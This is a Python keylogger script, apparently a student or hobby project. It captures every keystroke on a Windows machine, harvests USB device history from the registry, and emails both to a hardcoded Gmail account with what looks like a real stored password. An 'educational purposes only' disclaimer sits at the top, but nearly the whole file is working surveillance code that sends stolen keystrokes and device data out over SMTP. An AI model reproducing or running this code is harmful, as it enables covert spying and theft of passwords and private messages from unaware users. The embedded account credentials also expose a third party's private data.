#This is a keylogger it will send data for usb connections and any typed data to the email you input in EMAIL_ADDRESS and EMAIL_PASSWORD. It will send the data every 60 seconds.
#This program requires you to start it of your own accord and does not run on startup.
#This keqlogger is for educational purposes only and should not be used for malicious purposes. The author is not responsible for any misuse of this program.


from pynput import keyboard
import os
import smtplib
import time
import threading
import ctypes
import sys
import winreg


class Logger:
#credituals to access email and password for sending email
#also sent interval for how often to send email
    EMAIL_ADDRESS = "billbagons139@gmail.com"
    EMAIL_PASSWORD = "vztgviltynuremir"
    TIME_INTERVAL = 10
#creates a log variable to store the key presses
    def __init__(self):
        self.log = ""
#appends the key presses to the log variable
    def append_to_log(self, string):
        self.log = self.log + string
        
            
#in case of a special key being pressed, it will be stored in the log variable as well
    def on_press(self,key):
        try:
            self.append_to_log(key.char)
        except AttributeError:
            self.append_to_log(f"[{key.name}]")
#the function to send the email
    def send_email(self, email, password, message):
        server = smtplib.SMTP("smtp.gmail.com",587)
        server.starttls()
        server.login(email, password)
        server.sendmail(email, email, message)
        server.quit() 

    #Jakes code
def windows_check():
    return sys.platform == 'win32'

# Check that admin privileges are enabled via boolean. 1 = true, 0 = false

def admin_check():
    if not windows_check():
        return False
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except (AttributeError, OSError): # AE -> checks feature exists, OSE -> checks that feature executes properly
        return False

def parse_win_instance_id(device_id):
    enumerator = ""
    vid = ""
    pid = ""
    interface_tag = ""
    instance_id = ""
    serial_number = ""
    is_pseudo_serial = False

    parts = device_id.split("\\")
    if len(parts) == 3:
        enumerator = parts[0].upper()
        vid_pid = parts[1]
        instance_id = parts[2]

        # Cuts vid_pid string into separate pid, vid, accounting for possible interface tag
        vid_pid_split = vid_pid.split("&")
        for part in vid_pid_split:
            part_upper = part.upper()
            if part_upper.startswith("VID_"):
                vid = part_upper.replace("VID_", "")
            elif part_upper.startswith("PID_"):
                pid = part_upper.replace("PID_", "")
            elif part_upper.startswith("MI_"):
                interface_tag = part_upper.replace("MI_", "")

        # Checks if serial number is real or fake
        # Checks that the instance ID isn't empty or a single character
        # If second character in string is '&', it is a pseudo serial number
        # If true, makes is_pseudo_serial true and does not split the instance id
        if len(instance_id) >= 2 and instance_id[1] == "&":
            is_pseudo_serial = True
            serial_number = instance_id
        else:
            serial_number = instance_id.split("&")[0]

    return {
        "device_instance_id": device_id,
        "enumerator": enumerator,
        "vid": vid,
        "pid": pid,
        "interface_tag": interface_tag,
        "instance_id": instance_id,
        "serial_number": serial_number,
        "is_pseudo_serial": is_pseudo_serial,
    }

# Collect Retroactive USB Data from Registry
# Gather enumerator \USB, Subkey1 (Hardware ID) and Subkey2 (Instance ID)

# Finds which hardware and serial folders exist
def get_subkeys(path):
    subkeys = []
    try:
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path) as key:
            count = winreg.QueryInfoKey(key)[0]
            for i in range(count):
                name = winreg.EnumKey(key, i)
                subkeys.append(name)
    except OSError:
        return []
    return subkeys

# Pulls FriendlyName from found folders
def get_value(path, value_name):
    try:
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path) as key:
            value, _ = winreg.QueryValueEx(key, value_name)
            return str(value)
    except OSError:
        return ""


# Opens USB and USBSTOR
# Loops through every Hardware folder, skips ROOT_HUB folders (motherboard USB Controller)
# Grabs the serial number inside each hardware folder
# Looks for a friendly name
# Creates a device ID and sends it to parse_win_instance_id

def collect_registry_usb_devices():
    if not windows_check():
        return []

    devices = []

    for enumerator in ("USB", "USBSTOR"):
        enum_path = f"SYSTEM\\CurrentControlSet\\Enum\\{enumerator}"

        for hardware_folder in get_subkeys(enum_path):
            if hardware_folder.upper().startswith("ROOT_HUB"): # Skips built-in motherboard usb controller
                continue

            hardware_file_path = f"{enum_path}\\{hardware_folder}" #SYSTEM\CurrentControlSet\Enum\USB\VID_03F0&PID_089

            for serial_folder in get_subkeys(hardware_file_path):
                device_path = f"{hardware_file_path}\\{serial_folder}" #SYSTEM\CurrentControlSet\Enum\USB\VID_03F0&PID_089D\000000000000

                name = get_value(device_path, "FriendlyName") or "N/A" #Opens file and scrapes FriendlyName

                device_id = f"{enumerator}\\{hardware_folder}\\{serial_folder}" #Combines enum, vid pid, serial number
                usb_device_record = parse_win_instance_id(device_id)
                usb_device_record["friendly_name"] = name

                devices.append(usb_device_record)

    return devices

def export_usb_audit(devices, filename="usb_history.txt"):
    with open(filename, "w", encoding="utf-8") as audit_report:
        audit_report.write(f"{len(devices)} USB Devices Found\n\n")

        for device in devices:
            for key, value in device.items():
                audit_report.write(f"{key}: {value}\n")
            audit_report.write("\n")


def main():
    if not windows_check():
        print("Error: This script only runs on Windows.")
        sys.exit(1)

    if not admin_check():
        print("Note: Running without Administrator privileges.")

    devices = collect_registry_usb_devices()
    export_usb_audit(devices)
    print(f"Done! Saved {len(devices)} devices to usb_history.txt")

if __name__ == "__main__":
    main()

#shorthand for the logger class
logger = Logger()
#listens for key presses and appends them to the log variable
def keypress():
    with keyboard.Listener(on_press=logger.on_press) as listener:
        listener.join()
#sends the email every 60 seconds with the log variable as the message
def send_report_of_log():
    while True:
        time.sleep(logger.TIME_INTERVAL)
        if logger.log:
            logger.send_email(logger.EMAIL_ADDRESS, logger.EMAIL_PASSWORD, logger.log)
            logger.log = ""

def send_report_of_audit():
    while True:
        time.sleep(logger.TIME_INTERVAL)
        with open("usb_history.txt", "r", encoding="utf-8") as f:
            audit_log = f.read()
        if audit_log:
            logger.send_email(logger.EMAIL_ADDRESS, logger.EMAIL_PASSWORD, audit_log)
            audit_log = ""
def debug():
        with open("usb_history.txt", "r", encoding="utf-8") as f:
            print(f.read())


#debugging purpose
#def report():
#    while True:
#        time.sleep(10)
#        print(logger.log)

#mainly to run the keylogger and send the email every 60 seconds without an issue
input_thread = threading.Thread(target=keypress)
report_thread = threading.Thread(target=send_report_of_log)
#debug_thread = threading.Thread(target=debug)
audit_thread = threading.Thread(target=send_report_of_audit)

input_thread.start()
report_thread.start()
#debug_thread.start()
audit_thread.start()

